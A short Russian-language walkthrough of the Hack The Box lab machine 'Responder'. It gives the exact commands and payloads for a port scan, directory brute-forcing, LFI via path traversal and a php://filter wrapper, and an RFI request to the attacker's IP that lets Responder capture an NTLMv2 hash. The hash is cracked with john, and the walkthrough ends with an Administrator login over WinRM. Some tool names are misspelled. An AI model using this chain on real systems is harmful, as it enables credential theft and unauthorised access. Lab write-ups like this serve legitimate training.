# Responder 
sudo nmap -sS -p- -PN выполняем SYN сканирование всех портов пропуская их обнаружение  
добавим ip машины в /etc/hosts c именем unika.htb  
выполняем brute-force directory по списку directory-list-lowercase-2.3-medium.txt на наличие файлов php  
gobuster dir -w /usr/share/dirbuster/wordlist/directory-list-lowercase-2.3-medium.txt -u http://unika.htb -x php   
http://unika.htb/index.php?page=../../../../../../../../windows/system32/drivers/etc/hosts эксплуатируем LFI в параметр pages 
http://unika.htb/index.php?page=C:/windows/system32/drivers/etc/hosts или вот так
с https://book.hacktricks.xyz/pentesting-web/file-inclusion берем из раздела LFI RFI using php wrappers и вставляет в параметр page  
http://unika.htb/index.php?page=php://filter/convert.base64-encode/resource=index.php получаем index.php в base 64, можем расшифровать base64 -d  
 
![image](https://user-images.githubusercontent.com/78591668/164404261-c974ae18-8192-43bf-ae6e-ddb4d9d8abe6.png)  
затем с используем RFI //ip_вашего_интерфейса/somefile и включаем программу responder (инструмент для выполнения атак mitm)  
responder -I tun0  
снова выполняем запрос http://unika.htb/index.php?page=10.10.14.26/somefile  
видим в терминале что получили NTLMv2 hash  

![image](https://user-images.githubusercontent.com/78591668/164613262-f101d43d-2288-4cb6-a98e-4eeaa1f17967.png)  
копируем, создаем файл с название hash и вставляем туда значение  
затем расшифровываем с помощью программы john и словаря rockyou  
john --wordlost=/usr/share/wordlist/rockyou.txt hash  
получаем пароль badminton  
подключаемся на машину используя eval-winrm  
eval-winrm -i 10.129.50.153 -u Administrator -p badminton  
в директориях находим файл flag.











 